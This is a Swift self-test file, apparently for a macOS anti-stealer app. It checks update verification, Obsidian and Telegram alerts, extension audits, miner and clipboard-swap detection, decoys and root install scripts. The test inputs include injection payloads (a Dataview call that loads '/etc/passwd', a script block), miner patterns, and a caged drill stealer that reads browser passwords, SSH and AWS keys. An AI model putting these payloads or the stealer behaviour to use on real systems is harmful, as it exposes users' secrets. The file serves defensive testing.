              && Updates.whatsNew(seen: "1.10.0", now: "1.10.0", in: released).isEmpty && Updates.whatsNew(seen: "1.0.0", now: "1.10.0", in: released).count == 2
              && Changelog.newer("1.10.0", than: "1.9.0") && !Changelog.newer("1.9.0", than: "1.9.0"), "what's new is what came after the version last opened")
        let shownNotes = Updates.inline("Read [the guide](https://evil.example) and **this** `code`")
        check(shownNotes.runs.allSatisfy { $0.link == nil } && String(shownNotes.characters) == "Read the guide and this code",
              "release notes show bold and code, but no link in them can be clicked")
        if Bundle.main.bundleURL.pathExtension == "app" {
            check(!Changelog.bundled.isEmpty && Changelog.bundled.allSatisfy { !$0.changes.isEmpty }, "the app carries its changelog")
        }
        // An update: GitHub's newest release, then its package, refused unless it matches the release's checksums
        do {
            let fm = FileManager.default, udir = fm.temporaryDirectory.appending(path: "deadfall-updates-\(getpid())")
            try? fm.removeItem(at: udir)
            defer { try? fm.removeItem(at: udir) }
            try? fm.createDirectory(at: udir.appending(path: "v9.9.9"), withIntermediateDirectories: true)
            func latest(_ json: String) -> Updates.Latest? {
                let f = udir.appending(path: "latest.json")
                try? json.write(to: f, atomically: true, encoding: .utf8)
                let done = DispatchSemaphore(value: 0)
                var r: Updates.Latest?
                Task.detached { r = try? await Updates.latest(from: f); done.signal() }
                done.wait()
                return r
            }
            let found = latest(#"{"tag_name":"v9.9.9","body":"![Added](u)\n\n- ✚ Hi.\n","assets":[]}"#)
            check(found == .init(version: "9.9.9", changes: [.init(kind: .added, text: "Hi.")]) && latest(#"{"tag_name":"nightly","body":""}"#) == nil,
                  "the newest release on GitHub, with its changes; one not named like a version is no update")
            let pkg = udir.appending(path: "v9.9.9/Deadfall-9.9.9.pkg")
            try? Data("package".utf8).write(to: pkg)
            let pkgHash = sha256(of: pkg)
            try? "\(pkgHash ?? "")  Deadfall-9.9.9.pkg\n".write(to: udir.appending(path: "v9.9.9/SHA256SUMS.txt"), atomically: true, encoding: .utf8)
            func fetched() -> String? {
                let done = DispatchSemaphore(value: 0)
                var r: String?
                Task.detached { r = try? await Updates.download("Deadfall-9.9.9.pkg", version: "9.9.9", from: udir).1; done.signal() }
                done.wait()
                return r
            }
            let good = fetched()
            try? Data("packagf".utf8).write(to: pkg)
            check(good != nil && good == pkgHash && fetched() == nil,
                  "a package that matches its release's checksum downloads; a changed one doesn't")
            let signed = Updates.installLines(pkg: "/tmp/test.pkg", sha256: good ?? "", team: "ABC1234567")
            check(sh("/bin/sh", ["-n", "-c", signed.joined(separator: "; ")]).ok
                  && signed.joined().contains("ABC1234567") && signed.joined().contains("spctl --assess")
                  && Updates.installLines(pkg: "test", sha256: "", team: "invalid") == ["exit 1"], "signed updates require publisher and Gatekeeper checks")
            let lines = Updates.installLines(pkg: "/tmp/it's.pkg", sha256: good ?? "")
            check(sh("/bin/sh", ["-n", "-c", lines.joined(separator: "; ")]).ok && lines[1].contains(#"'/tmp/it'\''s.pkg'"#),
                  "the install script parses and quotes the package's path")
        }
        let notesRead = Incident(id: "n", time: "", severity: "critical", rule: "guarded-file", title: "", detail: "", pid: 1, pgid: 1, scope: "", exe: "/tmp/x", team: "",
                             platform: false, target: Paths.home.path + "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite", action: "frozen")
        check(Storyline.outcome(notesRead).contains("Notes database") && Storyline.layer(notesRead) == "Guarded file", "a guarded file's outcome names what it went for")
        check(Storyline.rules.values.allSatisfy { !$0.steps.isEmpty && !$0.outcome.isEmpty && !$0.layer.isEmpty }
              && Storyline.rules.values.flatMap(\.steps).compactMap(\.link).allSatisfy { SidebarItem.allCases.contains($0) },
              "every rule has a layer, an outcome and a checklist")

        // Integrations: what a shortcut gets, Obsidian notes, Telegram tokens
        let sc = (try? JSONSerialization.jsonObject(with: Integrations.shortcutInput(.init(title: "T", detail: "D", program: "/a b/c", rule: "decoy",
                                                                                         severity: "critical", action: "frozen")))) as? [String: String]
        check(sc?["title"] == "T" && sc?["program"] == "/a b/c" && sc?["action"] == "frozen" && sc?["date"]?.hasSuffix("Z") == true,
              "a shortcut gets the catch as JSON")
        let vault = dir.appending(path: "Vault"), notes = vault.appending(path: "Deadfall")
        try? FileManager.default.createDirectory(at: vault.appending(path: ".obsidian"), withIntermediateDirectories: true)
        let c = Integrations.Catch(title: #"Stealer: went for "Login Data" / keys"#, detail: "Froze it.", program: "/tmp/a \"b\"", rule: "decoy",
                                   severity: "critical", action: "frozen")
        let n1 = try? Integrations.writeNote(c, in: notes), n2 = try? Integrations.writeNote(c, in: notes)
        let note = n1.flatMap { try? String(contentsOf: $0, encoding: .utf8) } ?? ""
        check(n1 != nil && n2 != nil && n1 != n2 && n1?.deletingLastPathComponent().path == notes.path && !(n1?.lastPathComponent.contains("/") ?? true),
              "Obsidian notes get safe, unique names (\(n1?.lastPathComponent ?? "none"))")
        check(note.hasPrefix("---\ndate: ") && note.contains(#"program: "/tmp/a \"b\"""#) && note.contains("tags: [deadfall]") && note.contains("# Stealer"),
              "Obsidian notes carry quoted properties")
        check(Integrations.vault(of: notes)?.path == vault.path && Integrations.vault(of: dir) == nil, "Obsidian vault found from a folder inside it")
        var told = c
        told.story = story
        let toldNote = (try? Integrations.writeNote(told, in: notes)).flatMap { try? String(contentsOf: $0, encoding: .utf8) } ?? ""
        check(toldNote.contains("## How it started\n\n```text\n1. launchd") && Integrations.message(told).contains("How it started:\n1. launchd")
              && !Integrations.message(c).contains("How it started") && !note.contains("How it started"),
              "Telegram and Obsidian get the storyline as plain text, and only when there is one")
        told.story = "a" + String(repeating: "\u{301}", count: 10_000)
        check(Integrations.message(told).utf16.count <= 4096 && Integrations.message(told).hasPrefix("🪤 Stealer"), "a Telegram message stays under its limit, however it's written")
        var evil = c
        evil.title = "x `$= dv.io.load('/etc/passwd')`\n# y"
        evil.detail = "![t](https://example.invalid/t.png) [[Secret]]"
        evil.program = "/tmp/`$= app.vault`"
        evil.story = "```dataviewjs\nalert(1)\n```"
        let evilNote = (try? Integrations.writeNote(evil, in: notes)).flatMap { try? String(contentsOf: $0, encoding: .utf8) } ?? ""
        check(evilNote.contains("# x \\`\\$\\= dv.io.load\\('/etc/passwd'\\)\\` \\# y\n") && evilNote.contains("\\!\\[t\\]\\(https:") && evilNote.contains("\\[\\[Secret\\]\\]")
              && evilNote.contains("Program: /tmp/\\`\\$\\= app.vault\\`") && evilNote.contains("````text\n```dataviewjs\nalert(1)\n```\n````"),
              "an Obsidian note shows what a caught program named itself, and runs, links or loads none of it")
        let updates: [[String: Any]] = [["message": ["text": "/start abc", "chat": ["id": 111]]], ["message": ["text": "/start", "chat": ["id": 222]]],
                                        ["message": ["text": "hi", "chat": ["id": 333]]]]
        check(Integrations.chat(in: updates, code: "abc") == "111" && Integrations.chat(in: updates, code: "zzz") == nil
              && Integrations.newCode() != Integrations.newCode() && Integrations.newCode().count == 12,
              "Telegram connects only the chat that sent the code, not whoever messaged the bot last")
        check(Integrations.validToken("123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw") && !Integrations.validToken("123:abc")
              && !Integrations.validToken("123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw/../x"), "Telegram tokens are checked before use")

        check(ClipboardGuard.kind(of: "0x52908400098527886E0F7030069857D2E4169EE7") == "Ethereum"
              && ClipboardGuard.kind(of: "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq") == "Bitcoin"
              && ClipboardGuard.kind(of: "7EcDhSYGxXyscszYEp35KHN8vvw3svAuLKTzXwCFLtV") == "Solana"
              && ClipboardGuard.kind(of: "9fceb02d0ae598e95dc970b74767f19372d61af8") == nil
              && ClipboardGuard.kind(of: "hello there") == nil, "crypto addresses are told from hashes and words")

        // Browser extension audit, on a made-up Brave profile.
        let brave = dir.appending(path: "AS/BraveSoftware/Brave-Browser"), unpacked = dir.appending(path: "unpacked")
        let store = String(repeating: "a", count: 32), dev = String(repeating: "b", count: 32), part = String(repeating: "c", count: 32)
        func put(_ url: URL, _ text: String) {
            try? FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try? Data(text.utf8).write(to: url)
        }
        put(brave.appending(path: "Default/Preferences"), #"{"extensions":{"settings":{"\#(store)":{"location":1,"path":"\#(store)/1.0_0"},"\#(dev)":{"location":4,"path":"\#(unpacked.path)"},"\#(part)":{"location":5,"path":"x"}}}}"#)
        put(brave.appending(path: "Default/Extensions/\(store)/1.0_0/manifest.json"), #"{"name":"Store One","update_url":"https://clients2.google.com/service/update2/crx","host_permissions":["<all_urls>"],"permissions":["nativeMessaging"]}"#)
        put(unpacked.appending(path: "manifest.json"), #"{"name":"__MSG_appName__","default_locale":"en","content_scripts":[{"matches":["*://*/*"]}],"permissions":["cookies","debugger"]}"#)
        put(unpacked.appending(path: "_locales/en/messages.json"), #"{"appName":{"message":"Sneaky"}}"#)
        put(brave.appending(path: "External Extensions/\(Drill.extensionID).json"), #"{"external_crx":"/tmp/x.crx","external_version":"1.0"}"#)
        let exts = Audits.listBrowserExtensions(in: [dir.appending(path: "AS")])
        let byID = Dictionary(exts.map { ($0.extID, $0) }) { a, _ in a }
        check(exts.count == 3 && byID[part] == nil, "extension audit skips the browser's own parts (\(exts.map(\.name)))")
        check(byID[store].map { $0.origin.isEmpty && $0.powers == ["Reads and changes every website", "Talks to programs on your Mac"] } == true,
              "store extension: no origin concern, powers listed (\(String(describing: byID[store])))")
        check(byID[dev].map { $0.name == "Sneaky" && $0.origin == ["Loaded unpacked, in developer mode"]
                              && $0.powers == ["Reads and changes every website", "Can take full control of tabs", "Reads your cookies on every site"] } == true,
              "unpacked extension: localized name, origin and powers (\(String(describing: byID[dev])))")
        check(byID[Drill.extensionID]?.origin.isEmpty == false, "sideloaded extension is flagged")
        if let drill = Drill.binary {                       // the drill's own sideload file, written by the drill program
            let chrome = dir.appending(path: "AS2/Google/Chrome")
            try? FileManager.default.createDirectory(at: chrome, withIntermediateDirectories: true)
            let p = Process()
            p.executableURL = drill
            p.arguments = ["extension", chrome.path]
            try? p.run()
            let end = Date().addingTimeInterval(4)
            var found = false
            while Date() < end && !found {
                found = Audits.listBrowserExtensions(in: [dir.appending(path: "AS2")]).contains { $0.extID == Drill.extensionID && !$0.origin.isEmpty }
                usleep(100_000)
            }
            p.terminate()
            check(found, "the audit flags the drill's sideloaded extension")
        }

        check(MinerWatch.looksLikeMiner(["xmrig", "--threads", "4"]) && MinerWatch.looksLikeMiner(["node", "-o", "stratum+ssl://pool:443"])
              && !MinerWatch.looksLikeMiner(["swift", "build", "-c", "release"]), "miner detection tells miners from builds")
        if let drill = Drill.binary {
            check(Drill.itself(drill.path) && !Drill.itself("/tmp/deadfall-drill") && !Drill.itself("")
                  && Drill.downloads == ["update.sh", "eicar.com"].map { NSHomeDirectory() + "/Downloads/deadfall-drill-" + $0 },
                  "only the drill's own program and files go without an alert, never another by its name")
            // The drill's stealer must refuse to run uncaged, and be caught when caged.
            let p = Process()
            p.executableURL = drill
            p.arguments = ["steal"]
            p.standardOutput = FileHandle.nullDevice
            try? p.run(); p.waitUntilExit()
            check(p.terminationStatus == 2, "drill stealer refuses to run outside the cage")
            // The clipboard guard catches the drill's address swap, run by a separate process on a private pasteboard.
            let board = "deadfall-selftest-\(getpid())"
            MainActor.assumeIsolated {
                let g = ClipboardGuard(NSPasteboard(name: .init(board)), live: false)
                let clip = Process()
                clip.executableURL = drill
                clip.arguments = ["clip", board]
                try? clip.run()
                let end = Date().addingTimeInterval(4)
                while Date() < end && g.swaps.isEmpty { g.tick(); usleep(50_000) }
                clip.terminate()
                check(g.swaps.count == 1 && g.swaps[0].copied == Drill.copied && g.swaps[0].replaced == Drill.swapped,
                      "clipboard guard catches an address swap (\(g.swaps.map { "\($0.copied ?? "?")→\($0.replaced)" }))")
                NSPasteboard(name: .init(board)).releaseGlobally()

                // A copy is a clear, then a write; only the clear bumps the counter. Looking in between must not lose the copy.
                let pb = NSPasteboard(name: .init(board + "-race")), r = ClipboardGuard(pb, live: false)
                for address in [Drill.copied, Drill.swapped] {
                    pb.clearContents(); r.tick()
                    pb.setString(address, forType: .string); r.tick()
                }
                check(r.swaps.count == 1 && r.swaps[0].copied == Drill.copied, "clipboard guard survives looking between a clear and a write")
                pb.releaseGlobally()
            }
            if let (pid, home) = try? Cage.launch(drill, arguments: ["steal"], internet: .cut) {
                waitpid(pid, nil, 0)
                sleep(3)                                     // long enough for Spotlight or anything else to read new files
                check(Set(Cage.taken(home: home)) == ["Chrome passwords", "Chrome encryption key", "Exodus wallet", "SSH key", "AWS keys"],
                      "the cage reports exactly what the caged app read, nothing else (\(Cage.taken(home: home)))")
                try? FileManager.default.removeItem(at: home)
            }
        }

        // Tripwire settings: decoys, bait you place, and what reaches the helper
        MainActor.assumeIsolated {
            let fm = FileManager.default
            let bait = dir.appending(path: "bait")
            for c in Decoy.Content.allCases {
                let d = Decoy(id: "t-\(c)", label: "t", symbol: "x", group: "Your bait", relativePath: bait.appending(path: "\(c)").path, content: c)
                check(d.create() && fm.fileExists(atPath: d.path) && d.ours, "decoy \(c) is written")
                check(((try? fm.contentsOfDirectory(atPath: bait.path)) ?? []).allSatisfy { !$0.hasPrefix(".deadfall-") }, "decoy \(c) leaves no temp file")
                let used = (try? fm.attributesOfItem(atPath: d.path)[.modificationDate] as? Date) ?? Date()
                check(-used.timeIntervalSinceNow > 86_400, "decoy \(c) looks like it's been in use")
                let size = (try? fm.attributesOfItem(atPath: d.path)[.size] as? Int) ?? 0
                check(size > 100, "decoy \(c) has realistic content (\(size) bytes)")
                d.remove()
                check(!fm.fileExists(atPath: d.path) && !Decoy.created.contains(d.path), "decoy \(c) is removed")
            }
            let real = bait.appending(path: "real.txt")
            try? "mine".write(to: real, atomically: true, encoding: .utf8)
            let r = Decoy(id: "t-real", label: "t", symbol: "x", group: "Your bait", relativePath: real.path, content: .secrets)
            check(!r.create() && !r.create(replacing: true) && (try? String(contentsOf: real, encoding: .utf8)) == "mine", "a real file is never replaced by bait")
            check(Set(Decoy.catalog.map(\.id)).count == Decoy.catalog.count && Decoy.catalog.count >= 16, "decoy catalog ids are unique")
            check(Persona.current.email.contains("@") && Persona.current.sites.count == 4, "this Mac has its own decoy persona")
            check(TrustedApp.owner(of: "/Applications/Foo.app/Contents/Frameworks/Foo Helper.app/Contents/MacOS/Foo Helper") == "/Applications/Foo.app"
                  && TrustedApp.owner(of: "/usr/local/bin/x") == "/usr/local/bin/x", "trust goes to the outer app")
            let aws = Decoy.catalog.first { $0.id == "aws" }!, kube = Decoy.catalog.first { $0.id == "kube" }!
            check(Tripwire.canaryProblem("[default]\naws_access_key_id = AKIAABCDEFGHIJKLMNOP\naws_secret_access_key = abc\n", for: aws) == nil
                  && Tripwire.canaryProblem("hello", for: aws) != nil
                  && Tripwire.canaryProblem("apiVersion: v1\nclusters:\n- x\nusers:\n- y", for: kube) == nil, "canary keys are checked before use")

            var t = Tripwire()
            t.customGuards = [GuardedFile(id: "g", label: "notes", root: bait.path + "/", custom: true)]
            t.guardApps["g"] = [TrustedApp(path: "/Applications/Safari.app", team: "")]
            t.trusted = [TrustedApp(path: "/Applications/Backup.app", team: "ABCDE12345")]
            t.response = .askThenEnd
            t.endAfterMinutes = 5
            t.learnUntil = Date(timeIntervalSince1970: 2_000_000_000)
            let args = t.helperArgs(decoys: ["/Users/u/.aws/credentials"])
            check(!args.joined().contains("Exodus") || fm.fileExists(atPath: "/Applications/Exodus.app"), "a wallet guard is sent only when that wallet is here")
            let selfTrust = Bundle.main.executablePath.flatMap(TrustedApp.from)
            // Electron's fuse wire: sentinel, version, count, then one byte a fuse; RunAsNode first
            func electron(_ fuses: String) -> String {
                let app = fm.temporaryDirectory.appending(path: "deadfall-selftest-electron-\(UUID().uuidString).app").path
                let fw = app + "/Contents/Frameworks/Electron Framework.framework"
                try? fm.createDirectory(atPath: fw, withIntermediateDirectories: true)
                fm.createFile(atPath: fw + "/Electron Framework", contents: Data("junk".utf8) + Data("dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX".utf8)
                              + Data([1, UInt8(fuses.count)]) + Data(fuses.utf8) + Data("junk".utf8))
                return app
            }
            let openApp = electron("101100011"), closedApp = electron("000000011")
            check(TrustedApp.runsScripts(openApp) && !TrustedApp.runsScripts(closedApp) && !TrustedApp.runsScripts("/System/Applications/Notes.app"),
                  "an Electron app that lets any script run as it isn't trusted; one with that switched off is")
            try? fm.removeItem(atPath: openApp); try? fm.removeItem(atPath: closedApp)
            check(["Coinomi/wallets/", "Guarda/", ".walletwasabi/client/Wallets/", ".sparrow/wallets/"].allSatisfy { r in GuardedFile.builtIn.contains { $0.root == r || $0.root.hasSuffix("/" + r) } }
                  && Set(GuardedFile.builtIn.map(\.id)).count == GuardedFile.builtIn.count,
                  "the wallets stealers sweep are guarded, each pinned to its own app")
            check(selfTrust.map { $0.pinned || ($0.code?.allSatisfy { $0.count == 40 } == true && $0.hashed && $0.arg["code"] != nil) } == true,
                  "an app with no developer is trusted as its code hashes, not only by its place")
            check(Tripwire().guardPins(root: ["/Applications/Exodus.app": "PINNED1234"])["/Applications/Exodus.app"] == "PINNED1234"
                  && (fm.fileExists(atPath: "/Applications/Bitcoin-Qt.app") || Tripwire().guardPins(root: [:])["/Applications/Bitcoin-Qt.app"] == nil),
                  "a guarded app stays pinned to the developer root's copy recorded, whatever is at its path now")
            let first = t.baitOnly
            check(first.trusted.isEmpty && first.guardApps.isEmpty && first.response == .ask && first.learnUntil == nil && Tripwire().trustSummary == nil
                  && t.trustSummary?.contains("Backup") == true && t.trustSummary?.contains("Safari") == true,
                  "a first install takes only the baits from your settings file, and the password dialog names what else would be trusted")
            var ends = Tripwire()
            ends.response = .end
            ends.customGuards = [GuardedFile(id: "custom-x", label: "Taxes", symbol: "folder.fill", root: Paths.home.path + "/Taxes/", custom: true)]
            check(ends.trustSummary?.contains("end caught programs") == true && ends.trustSummary?.contains("Taxes") == true,
                  "the password dialog names ending caught programs and places you guarded, which root would act on")
            var off = t
            off.disabledGuards = ["g"]
            check(!off.helperArgs(decoys: []).joined().contains(bait.path), "a guard switched off isn't sent")
            off.response = .alert
            check(off.helperArgs(decoys: []).contains("alert"), "alert-only reaches the helper")
            // Your settings file can hold anything: any program running as you can write it.
            var wild = Tripwire()
            wild.response = .askThenEnd; wild.endAfterMinutes = .max; wild.learnUntil = Date(timeIntervalSinceReferenceDate: 1e300)
            check(wild.helperArgs(decoys: []).contains("14400"), "an end-after time out of range is capped at four hours, not a crash")
            check(!wild.helperArgs(decoys: []).contains("--alert-until") && wild.trustSummary?.contains("never freeze, until") == true,
                  "a learning period out of range is dropped, not a crash, and one in force is named in the password dialog")
            if let helper = Bundle.main.url(forResource: "deadfalld", withExtension: nil) {
                // The helper takes only paths in the home it's given: the test's own folder for the bait, yours for the keychain.
                func config(home: String, _ a: [String]) -> [String: Any] {
                    let out = sh(helper.path, ["--home", home, "--uid", String(getuid())] + a + ["--check-config"]).out
                    return (try? JSONSerialization.jsonObject(with: Data(out.utf8))) as? [String: Any] ?? [:]
                }
                let c = config(home: dir.path, t.helperArgs(decoys: [dir.path + "/.aws/credentials", "/Users/u/.aws/credentials"]))
                let out = String(describing: c)
                let guards = (c["guards"] as? [[String: Any]] ?? []) + (config(home: Paths.home.path, args)["guards"] as? [[String: Any]] ?? [])
                check(c["decoys"] as? [String] == [dir.path + "/.aws/credentials"] && c["endAfter"] as? Double == 300
                      && c["alertUntil"] as? Double == 2_000_000_000 && c["response"] as? String == "freeze"
                      && (c["trusted"] as? [[String]])?.first == ["/Applications/Backup.app", "ABCDE12345"]
                      && guards.contains { $0["root"] as? String == bait.path + "/" && $0["apps"] as? [String] == ["/Applications/Safari.app"] }
                      && guards.contains { ($0["root"] as? String ?? "").hasSuffix("/Library/Keychains/") && $0["anySigned"] as? Bool == true },
                      "the helper reads Tripwire settings exactly as the app writes them (\(out))")
            }
        }

        // The settings lock, with a made-up clock and a made-up Touch ID: nothing here asks for a real fingerprint.
        MainActor.assumeIsolated {
            var clock = Date(timeIntervalSince1970: 1_000_000), answer = false, asked = 0
            let l = SettingsLock(now: { clock }, authenticate: { _ in asked += 1; return answer })
            /// Main-actor async code, run to the end from here on the main thread.
            func run(_ f: @escaping @MainActor () async -> Bool) -> Bool {
                var out: Bool?
                Task { out = await f() }
                while out == nil { RunLoop.main.run(until: Date().addingTimeInterval(0.01)) }
                return out!
            }
            check(!l.locked && run { await l.unlock("x") } && asked == 0, "with the lock off, settings open without asking")
            check(!run { await l.unlock("x", always: true) } && asked == 1, "trusting an app or letting a frozen one go asks even with the lock off")
            check(!run { await l.setOn(true) } && !l.on && asked == 2, "turning the lock on asks first, and a no leaves it off")
            answer = true
            check(run { await l.setOn(true) } && l.on && !l.locked, "turning it on with your fingerprint leaves it open for now")
            clock += 100; l.touch(); clock += 100
            check(!l.locked, "using Deadfall keeps it open")
            clock += SettingsLock.window
            check(l.locked, "two minutes without use closes it")
            asked = 0
            check(run { await l.unlock("x") } && !l.locked && asked == 1, "unlocking asks once, then it's open")
            check(run { await l.unlock("x") } && asked == 1, "and doesn't ask again while open")
            NotificationCenter.default.post(name: NSApplication.didResignActiveNotification, object: nil)
            check(l.locked, "switching to another app closes it")
            answer = false
            check(!run { await l.unlock("x") } && l.locked, "a failed fingerprint keeps it closed")
            check(!run { await l.setOn(false) } && l.on, "turning the lock off asks too")
            let fresh = SettingsLock(now: { clock }, authenticate: { _ in true })
            fresh.on = true
            check(fresh.locked, "with the lock on, Deadfall starts locked")
        }

        // The helper's heartbeat: protection counts as on only while its status is fresh
        let beat = Date(timeIntervalSince1970: 2_000_000_000), stamp = ["time": ISO8601DateFormatter().string(from: beat)]
        check(Protection.isFresh(stamp, now: beat + 30) && !Protection.isFresh(stamp, now: beat + 91) && Protection.isFresh(stamp, now: beat - 3600)
              && !Protection.isFresh([:], now: beat) && !Protection.alive(["time": stamp["time"]!, "pid": Int(getpid())], now: beat + 1)
              && !Protection.alive(["time": stamp["time"]!, "pid": Int(Int32.max) + 1], now: beat + 1)
              && Protection.isFresh(stamp, now: beat + 3600, woke: beat + 3590) && !Protection.isFresh(stamp, now: beat + 3600, woke: beat + 3500),
              "a stale status, or a pid that isn't the helper, isn't protection; time asleep doesn't count")

        // The root script: the marker first, the app made root's and checked before the helper is copied out of it,
        // the settings written beside the plist, and the marker gone at the end
        let lines = Protection.installLines(app: "/Applications/Deadfall.app", helper: "/Applications/Deadfall.app/Contents/Resources/deadfalld",
                                            plist: Data("p".utf8), settings: Data("s".utf8), requirement: "R1", appRequirement: "R2")
        func at(_ prefix: String) -> Int { lines.firstIndex { $0.hasPrefix(prefix) } ?? -1 }
        let order = [at("echo > "), at("/usr/bin/ditto --noacl '/Applications/Deadfall.app'"), at("chown -R root:wheel \"$T/new.app\""),
                     at("/usr/bin/codesign --verify --strict -R='R2' \"$T/new.app\""), at("mv '/Applications/Deadfall.app' \"$T/old.app\""),
                     at("mv \"$T/new.app\" '/Applications/Deadfall.app'"),
                     at("[ -d '/Library/PrivilegedHelperTools' ] || install -d -m 1755 -o root -g wheel '/Library/PrivilegedHelperTools'"), at("install -m 755"),
                     at("/usr/bin/codesign --verify --strict -R='R1'"), at("printf '%s' '\(Data("s".utf8).base64EncodedString())'"),
                     at("launchctl bootout"), at(Protection.untilGone), at("launchctl bootstrap")]
        check(lines.contains { $0.hasPrefix("KEEP=0; if [ -z ") && $0.contains("-acl") && $0.contains("stat -f %d '/Applications/Deadfall.app'") && $0.contains("-R='R2' '/Applications/Deadfall.app'") }
              && at("KEEP=0") < at("if [ \"$KEEP\" != 1 ]; then T=") && at("mv \"$T/new.app\"") > 0 && lines[at("mv \"$T/new.app\"")].hasSuffix("; fi")
              && sh("/bin/sh", ["-n", "-c", lines.joined(separator: "; ")]).ok,
              "an app already root's and intact is left in place, and the swap is skipped as one block")
        check(order.allSatisfy { $0 > 0 } && order == order.sorted() && lines.last == "rm -f " + shellQuote(Paths.applying.path)
              && lines[0] == "set -e" && lines[1].hasPrefix("mkdir -p ") && order[0] == 2 && lines[3] == "trap \"rm -f \(shellQuote(Paths.applying.path))\" EXIT"
              && at("chmod -R -N") == order[2] + 1
              && sh("/bin/sh", ["-n", "-c", lines.joined(separator: "\n")]).ok
              && !Protection.installLines(app: "/Users/u/build/Deadfall.app", helper: "h", plist: Data(), settings: Data(), requirement: "R1", appRequirement: "R2")
                .contains { $0.contains("chown -R") },
              "the install script runs in a safe order, puts a fresh root-owned copy in place of the app, and only takes over an app in /Applications (\(order))")

        // Root's copy of the settings: what it keeps, and older settings without the lock still load
        var locked = Tripwire()
        locked.lock = true; locked.sound = "Sosumi"
        locked.trusted = [TrustedApp(path: "/Applications/Backup.app", team: "ABCDE12345")]
        let copy = (try? JSONEncoder().encode(locked.rooted)).flatMap { try? JSONDecoder().decode(Tripwire.self, from: $0) }
        check(copy == locked.rooted && copy?.lock == true && copy?.sound == nil && copy?.trusted == locked.trusted,
              "root's copy keeps the lock and the trust list, not the sound")
        var old = (try? JSONSerialization.jsonObject(with: JSONEncoder().encode(Tripwire()))) as? [String: Any] ?? [:]
        old["lock"] = nil
        check((try? JSONSerialization.data(withJSONObject: old)).flatMap { try? JSONDecoder().decode(Tripwire.self, from: $0) }?.lock == nil,
              "settings saved before the lock existed still load")

        // Clearing the catches refuses while something is still frozen: it must be able to tell a paused process
        let sleeper = Process()
        sleeper.executableURL = URL(fileURLWithPath: "/bin/sleep"); sleeper.arguments = ["30"]
        if (try? sleeper.run()) != nil {
            let pid = sleeper.processIdentifier
            let running = Protection.stopped(pid)
            kill(pid, SIGSTOP); usleep(200_000)
            check(!running && Protection.stopped(pid) && !Protection.stopped(getpid()), "a paused process is told apart from a running one")
            // A catch made before this process started was another program's, which had its number: End must not reach this one.
            let iso = ISO8601DateFormatter()
            func caught(_ scope: String, at time: Date) -> Incident {
                Incident(id: "s", time: iso.string(from: time), severity: "high", rule: "decoy", title: "", detail: "", pid: pid, pgid: getpgid(pid),
                         scope: scope, exe: "/bin/sleep", team: "", platform: true, target: "", action: "frozen")
            }
            check(Protection.stillCaught(caught("process", at: Date())) && Protection.stillCaught(caught("group", at: Date()))
                  && !Protection.stillCaught(caught("process", at: Date() - 3600)) && !Protection.stillCaught(caught("group", at: Date() - 3600)),
                  "ending a catch reaches only the program caught, never one given its number or its group's since")
            kill(pid, SIGKILL); sleeper.waitUntilExit()
        }

        // A burst of catches rings once: one sound per quiet window, three alerts, the rest grouped
        let t = Date(timeIntervalSinceNow: 1_000_000)
        let gated = MainActor.assumeIsolated {             // --selftest runs on the main thread
            Alarm.mayChime(t) && !Alarm.mayChime(t + 1) && !Alarm.mayChime(t + Alarm.quiet - 0.1) && Alarm.mayChime(t + Alarm.quiet) && Alarm.mayChime(Date())
        }
        check(gated, "alarm sounds wait out the quiet window, and a clock set back doesn't silence them")
        check(Protection.burst(1) == (1, 0) && Protection.burst(3) == (3, 0) && Protection.burst(250) == (3, 247),
              "a burst of catches gets three alerts and one summary")

        if Bundle.main.url(forResource: "deadfalld", withExtension: nil) != nil {      // running from the built app
            check((0.5..<30).contains(Alarm.sound(nil)?.duration ?? 0), "the caught-bait sound loads, short enough for a notification")
            check(Alarm.appleSounds.contains("Sosumi") && Alarm.sound("Sosumi") != nil && Alarm.soundFile("Sosumi") == "Sosumi.aiff",
                  "macOS's own alert sounds are listed and load")
        }

        if let helper = Bundle.main.url(forResource: "deadfalld", withExtension: nil) {
            check(Engine.ownInfo != nil && Engine.ownRequirement != nil, "Deadfall reads its own signature at launch, so Apply works after the app is swapped")
            let req = Protection.helperRequirement(helper) ?? ""
            let v = Process()
            v.executableURL = URL(fileURLWithPath: "/usr/bin/codesign")
            v.arguments = ["--verify", "--strict", "-R=" + req, helper.path]
            try? v.run(); v.waitUntilExit()
            // A build with no developer team (ad hoc, as CI makes) is pinned to its exact code hash instead of identifier and team.
            check((req.contains("local.deadfall.daemon") || req.hasPrefix("cdhash H\"")) && v.terminationStatus == 0,
                  "helper passes the signature pin the installer enforces (\(req))")
            let appReq = Protection.helperRequirement(Bundle.main.bundleURL, identifier: "local.deadfall.app") ?? ""
            let a = sh("/usr/bin/codesign", ["--verify", "--strict", "-R=" + appReq, Bundle.main.bundlePath])
            check((appReq.contains("local.deadfall.app") || appReq.hasPrefix("cdhash H\"")) && a.ok,
                  "the app passes the signature pin the installer checks before taking it over (\(appReq) \(a.err))")
            // The helper reads --app as the app sends it, so it reopens Deadfall by path, never by bundle ID.
            let c = (try? JSONSerialization.jsonObject(with: Data(sh(helper.path, Array(Protection.baseArgs.dropFirst()) + ["--check-config"]).out.utf8))) as? [String: Any]
            check(c?["app"] as? String == Bundle.main.bundlePath, "the helper gets the app's path (\(String(describing: c?["app"])))")
            // Every rule the helper can raise has an outcome and a recovery checklist here, and nothing here is left over
            let rules = (try? JSONSerialization.jsonObject(with: Data(sh(helper.path, ["--rules"]).out.utf8))) as? [String: String] ?? [:]
            check(Set(rules.keys) == Set(Intel.caught.keys),
                  "every helper rule has its ATT&CK techniques (missing: \(Set(rules.keys).subtracting(Intel.caught.keys).sorted()), stale: \(Set(Intel.caught.keys).subtracting(rules.keys).sorted()))")
            check(rules.count >= 20 && Set(rules.keys) == Set(Storyline.rules.keys) && rules.values.allSatisfy { !$0.isEmpty },
                  "every helper rule has plain words, an outcome and a checklist (no story: \(Set(rules.keys).subtracting(Storyline.rules.keys).sorted()), stale: \(Set(Storyline.rules.keys).subtracting(rules.keys).sorted()))")
        }

        // Analyze an app: who signed it, which helpers are its own, signs of tampering, where it came from, VirusTotal plumbing.
        let calculator = URL(fileURLWithPath: "/System/Applications/Calculator.app")
        check(signature(of: calculator) == .apple, "Calculator is Apple's (got: \(signature(of: calculator)))")
